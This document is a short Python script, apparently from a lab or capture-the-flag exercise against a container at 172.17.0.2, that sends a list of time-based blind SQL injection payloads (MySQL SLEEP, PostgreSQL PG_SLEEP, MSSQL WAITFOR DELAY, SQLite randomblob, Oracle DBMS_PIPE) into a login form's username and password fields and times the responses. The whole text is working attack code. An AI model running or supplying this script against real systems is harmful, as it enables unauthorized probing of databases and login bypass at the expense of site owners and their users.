import requests, time
url="http://172.17.0.2/panel/index.php"
payloads = [
 "admin' AND SLEEP(2)-- -",
 "admin' AND (SELECT SLEEP(2))-- -",
 "admin' AND SLEEP(2)#",
 "admin' OR SLEEP(2)#",
 "admin' OR SLEEP(2)-- -",
 "admin' AND 1=(SELECT 1 FROM PG_SLEEP(2))-- -",
 "admin'; SELECT PG_SLEEP(2)-- -",
 "admin'; WAITFOR DELAY '0:0:2'-- -",
 "admin' AND randomblob(500000000)-- -",
 "admin'||randomblob(500000000)||'",
 "admin' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',2)-- -",
 "admin' AND 1=BENCHMARK(50000000,MD5(1))-- -",
 "admin' AND (SELECT 1 FROM (SELECT SLEEP(2))a)-- -",
 "admin\" AND SLEEP(2)-- -",
 "admin\") AND SLEEP(2)-- -",
 "admin') AND SLEEP(2)-- -",
 "admin' AND SLEEP(2) AND '1'='1",
 "admin' OR IF(1=1,SLEEP(2),0)-- -",
 "admin' AND IF(1=1,SLEEP(2),0)-- -",
 "admin' AND CASE WHEN 1=1 THEN SLEEP(2) ELSE 0 END-- -",
]
for field in ("username","password"):
    for p in payloads:
        data={"username":"admin","password":"x"}
        data[field]=p
        t=time.time()
        try:
            r=requests.post(url,data=data,timeout=10)
            dt=time.time()-t
            print(f"{field:8s} {dt:5.2f}s code={r.status_code} len={len(r.content)} payload={p}")
        except Exception as e:
            print(f"{field:8s} ERR {time.time()-t:.2f}s {p} {e}")
